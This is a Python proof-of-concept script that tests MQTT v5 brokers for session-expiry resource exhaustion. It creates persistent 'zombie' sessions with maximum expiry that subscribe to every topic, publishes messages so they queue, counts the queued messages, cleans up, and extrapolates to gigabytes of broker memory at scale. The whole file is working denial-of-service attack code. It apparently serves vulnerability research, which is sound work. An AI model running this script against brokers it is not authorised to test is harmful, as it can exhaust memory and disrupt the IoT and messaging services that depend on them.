#!/usr/bin/env python3
"""
PoC #06 — Session Expiry Interval Resource Exhaustion (MQTT v5.0)

Vulnerability:
  An attacker creates multiple persistent sessions with Session Expiry
  Interval set to the maximum value (0xFFFFFFFF ≈ 136 years), subscribes
  each to a wildcard topic ('#'), and disconnects. The broker retains
  these "zombie sessions" indefinitely.

  Every subsequent QoS 1/2 message published to any topic is queued
  into EVERY zombie session. With N zombie sessions and M messages:
    Total memory consumed ≈ N × M × avg_payload_size

  The attacker does not need to stay connected — the resource consumption
  grows passively as other clients publish messages.

Usage:
  python poc.py --host <broker> --port 8883 --tls --username <u> --password <p>
  python poc.py --host <broker> --port 8883 --tls \\
                --ca-cert ca.pem --client-cert cert.pem --client-key key.pem
  python poc.py --host localhost --port 1883 --sessions 10 --messages 500

Requirements:
  pip install paho-mqtt
"""

import argparse
import json
import ssl
import sys
import threading
import time
from datetime import datetime, timezone

try:
    import paho.mqtt.client as mqtt
    from paho.mqtt.enums import CallbackAPIVersion
    from paho.mqtt.properties import Properties
    from paho.mqtt.packettypes import PacketTypes
    CBV1 = CallbackAPIVersion.VERSION1
except ImportError:
    print("[ERROR] pip install paho-mqtt")
    sys.exit(1)

SEP = "=" * 70


def ts():
    return datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.%fZ")


def log(msg):
    print(f"  [{ts()}] {msg}")


def banner(title):
    print(f"\n{SEP}\n  {title}\n{SEP}")


def extract_sp(flags):
    """Extract Session Present as int from various paho-mqtt flag formats."""
    if isinstance(flags, dict):
        return int(flags.get('session present', 0))
    if hasattr(flags, 'session_present'):
        return int(flags.session_present)
    return int(flags)


def make_client(args, client_id):
    c = mqtt.Client(CBV1, client_id=client_id, protocol=mqtt.MQTTv5)
    c._connect_timeout = 30
    if args.tls:
        if args.ca_cert or args.client_cert:
            ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
            if args.ca_cert:
                ctx.load_verify_locations(args.ca_cert)
            else:
                ctx.load_default_certs()
            if args.client_cert and args.client_key:
                ctx.load_cert_chain(args.client_cert, args.client_key)
            c.tls_set_context(ctx)
        else:
            c.tls_set()
    if args.username:
        c.username_pw_set(args.username, args.password)
    return c


def clean_session(args, client_id):
    props = Properties(PacketTypes.CONNECT)
    props.SessionExpiryInterval = 0
    c = make_client(args, client_id)
    connected = threading.Event()
    c.on_connect = lambda *a: connected.set()
    c.connect(args.host, args.port, clean_start=True, properties=props)
    c.loop_start()
    connected.wait(timeout=10)
    time.sleep(0.3)
    c.disconnect()
    c.loop_stop()
    time.sleep(0.3)


def create_zombie_session(args, client_id, topic_filter="#"):
    props = Properties(PacketTypes.CONNECT)
    props.SessionExpiryInterval = 0xFFFFFFFF

    c = make_client(args, client_id)
    connected = threading.Event()
    subscribed = threading.Event()

    def on_connect(cl, u, flags, rc, properties=None):
        connected.set()

    def on_subscribe(cl, u, mid, rc, properties=None):
        subscribed.set()

    c.on_connect = on_connect
    c.on_subscribe = on_subscribe
    c.connect(args.host, args.port, clean_start=True, properties=props)
    c.loop_start()

    if not connected.wait(timeout=10):
        log(f"[ERROR] {client_id} could not connect")
        c.loop_stop()
        return False

    time.sleep(0.5)
    c.subscribe(topic_filter, qos=1)
    subscribed.wait(timeout=5)

    disc_props = Properties(PacketTypes.DISCONNECT)
    c.disconnect(properties=disc_props)
    c.loop_stop()
    time.sleep(0.5)
    return True


def publish_messages(args, topic, count, payload_size=200):
    c = make_client(args, "exhaust-publisher")
    connected = threading.Event()
    c.on_connect = lambda *a: connected.set()
    c.connect(args.host, args.port, clean_start=True)
    c.loop_start()

    if not connected.wait(timeout=10):
        log("[ERROR] Publisher could not connect")
        c.loop_stop()
        return

    time.sleep(0.5)
    payload = json.dumps({"data": "X" * payload_size})
    for i in range(count):
        c.publish(topic, payload, qos=1)
        if (i + 1) % 50 == 0:
            time.sleep(0.2)

    time.sleep(2)
    c.disconnect()
    c.loop_stop()


def reconnect_and_count(args, client_id, timeout=8):
    props = Properties(PacketTypes.CONNECT)
    props.SessionExpiryInterval = 0xFFFFFFFF

    received = []
    info = {}
    c = make_client(args, client_id)

    def on_connect(cl, u, flags, rc, properties=None):
        info["session_present"] = extract_sp(flags)

    def on_message(cl, u, msg):
        received.append(1)

    c.on_connect = on_connect
    c.on_message = on_message
    c.connect(args.host, args.port, clean_start=False, properties=props)
    c.loop_start()
    time.sleep(timeout)
    c.disconnect()
    c.loop_stop()

    return {
        "session_present": info.get("session_present", "?"),
        "messages_received": len(received),
    }


def main():
    parser = argparse.ArgumentParser(
        description="PoC #06 — Session Expiry Resource Exhaustion")
    parser.add_argument("--host", required=True)
    parser.add_argument("--port", type=int, default=1883)
    parser.add_argument("--tls", action="store_true")
    parser.add_argument("--username", default=None)
    parser.add_argument("--password", default=None)
    parser.add_argument("--ca-cert", default=None)
    parser.add_argument("--client-cert", default=None)
    parser.add_argument("--client-key", default=None)
    parser.add_argument("--sessions", type=int, default=5,
                        help="Number of zombie sessions")
    parser.add_argument("--messages", type=int, default=100,
                        help="Messages to publish while zombies offline")
    args = parser.parse_args()

    banner("PoC #06 — Session Expiry Resource Exhaustion")
    log(f"Target: {args.host}:{args.port} (TLS={args.tls})")
    log(f"Zombie sessions: {args.sessions}, Messages: {args.messages}")

    # Phase 1: Create zombie sessions
    banner("Phase 1: Create zombie sessions (expiry=MAX, subscribe '#')")
    zombie_ids = [f"zombie-{i:03d}" for i in range(args.sessions)]
    created = 0
    for cid in zombie_ids:
        clean_session(args, cid)
        if create_zombie_session(args, cid, "#"):
            created += 1
            log(f"Created: {cid} (SessionExpiry=0xFFFFFFFF, sub='#')")
        else:
            log(f"Failed: {cid}")
    log(f"Total zombie sessions created: {created}/{args.sessions}")

    if created == 0:
        log("[ERROR] No zombie sessions created, cannot proceed")
        return 1

    # Phase 2: Publish messages
    banner("Phase 2: Publish messages (all zombies are offline)")
    log(f"Publishing {args.messages} QoS 1 messages to 'sensor/telemetry'...")
    publish_messages(args, "sensor/telemetry", args.messages)
    log("Done.")

    # Phase 3: Reconnect and count
    banner("Phase 3: Reconnect zombies and count queued messages")
    total_queued = 0
    results = []
    for cid in zombie_ids:
        result = reconnect_and_count(args, cid, timeout=5)
        sp = result["session_present"]
        n = result["messages_received"]
        total_queued += n
        results.append(result)
        log(f"{cid}: session_present={sp}, queued_msgs={n}")

    # Phase 4: Cleanup
    banner("Phase 4: Cleanup")
    for cid in zombie_ids:
        clean_session(args, cid)
    log("All zombie sessions destroyed.")

    # Summary
    banner("SUMMARY")
    log(f"Zombie sessions created:        {created}")
    log(f"Messages published:             {args.messages}")
    log(f"Total messages queued (all):     {total_queued}")
    avg_per = total_queued / created if created > 0 else 0
    log(f"Average per zombie session:      {avg_per:.0f}")
    payload_est = total_queued * 220
    log(f"Estimated memory consumed:       {payload_est} bytes ({payload_est/1024:.1f} KB)")

    log("")
    if total_queued > 0:
        sessions_present = sum(1 for r in results if r["session_present"] == 1)
        log(f"Sessions with session_present=1: {sessions_present}/{created}")
        log("")
        log("[VULNERABILITY CONFIRMED]")
        log("")
        log("The broker honors Session Expiry Interval and queues messages")
        log("for offline persistent sessions. An attacker can exploit this:")
        log(f"  - Create {created} zombie sessions subscribed to '#'")
        log(f"  - Each session accumulated ~{avg_per:.0f} queued messages")
        log(f"  - Total: {total_queued} messages × ~220 bytes ≈ {payload_est/1024:.1f} KB")
        log("")
        log("At scale (1000 sessions × 10000 messages × 1KB):")
        log("  → 10 GB of broker memory consumed")
        log("  → Attacker stays disconnected, cost grows passively")
    else:
        log("[NOT VULNERABLE] No messages were queued for offline sessions")
        log("  Platform may not support persistent sessions or offline queuing.")

    return 0 if total_queued > 0 else 1


if __name__ == "__main__":
    sys.exit(main())
